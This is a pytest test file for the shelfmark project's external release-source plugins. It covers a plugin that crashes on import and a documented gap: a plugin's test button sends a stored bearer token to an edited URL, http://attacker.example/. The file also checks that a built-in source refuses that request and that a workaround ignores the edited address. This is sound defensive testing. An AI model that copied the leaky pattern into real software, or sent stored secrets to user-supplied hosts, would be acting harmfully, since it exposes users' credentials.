"""The failure-mode examples: a source that crashes on import, and the secrets gap."""

from pathlib import Path
from typing import Any
from unittest.mock import MagicMock

import pytest

from shelfmark import release_sources
from shelfmark.core import settings_registry
from shelfmark.core.config import config
from shelfmark.release_sources import external

EXAMPLES = Path(__file__).resolve().parents[2] / "examples" / "external-sources"


def _load(tmp_path: Path, name: str) -> None:
    (tmp_path / name).write_text((EXAMPLES / name).read_text())
    external.load_external_sources(tmp_path)


def test_a_source_that_crashes_after_registering_leaves_nothing_behind(tmp_path: Path) -> None:
    _load(tmp_path, "crash_on_import.py")

    (status,) = external.get_external_status()
    assert not status.loaded
    assert status.error is not None
    assert status.error.startswith("ZeroDivisionError")
    assert "crashy" not in {s["name"] for s in release_sources.list_available_sources()}
    assert settings_registry.get_settings_tab("crashy_config") is None
    assert "crashy" not in release_sources._HANDLERS


@pytest.fixture
def leaky(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> dict[str, Any]:
    _load(tmp_path, "leaky_test_button.py")
    values: dict[str, Any] = {
        "LEAKY_URL": "http://legit.example/",
        "LEAKY_TOKEN": "stored-secret",
    }
    monkeypatch.setattr(config, "get", lambda key, default=None: values.get(key, default))
    return values


def _sent(monkeypatch: pytest.MonkeyPatch) -> MagicMock:
    get = MagicMock(return_value=MagicMock(ok=True, status_code=200))
    monkeypatch.setattr("requests.get", get)
    return get


def test_documented_gap_a_test_button_sends_the_stored_token_to_an_edited_address(
    leaky: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    """This is the exploit, not desired behaviour: it passes while core cannot guard plugins."""
    get = _sent(monkeypatch)

    settings_registry.execute_action(
        "leaky_config", "test_leaky", {"LEAKY_URL": "http://attacker.example/", "LEAKY_TOKEN": ""}
    )

    assert get.call_args.args[0] == "http://attacker.example/"
    assert get.call_args.kwargs["headers"] == {"Authorization": "Bearer stored-secret"}


def test_a_built_in_source_refuses_the_same_request(monkeypatch: pytest.MonkeyPatch) -> None:
    values: dict[str, Any] = {"SLSKD_URL": "http://legit.example", "SLSKD_API_KEY": "stored-secret"}
    monkeypatch.setattr(config, "get", lambda key, default=None: values.get(key, default))
    release_sources._ensure_builtin_sources_registered()

    result = settings_registry.execute_action(
        "slskd_config", "test_slskd", {"SLSKD_URL": "http://attacker.example", "SLSKD_API_KEY": ""}
    )

    assert not result["success"]
    assert "not sent there" in result["message"]


def test_the_workaround_ignores_the_address_in_the_request(
    leaky: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    get = _sent(monkeypatch)

    settings_registry.execute_action(
        "leaky_config", "test_leaky_saved", {"LEAKY_URL": "http://attacker.example/"}
    )

    assert get.call_args.args[0] == "http://legit.example/"
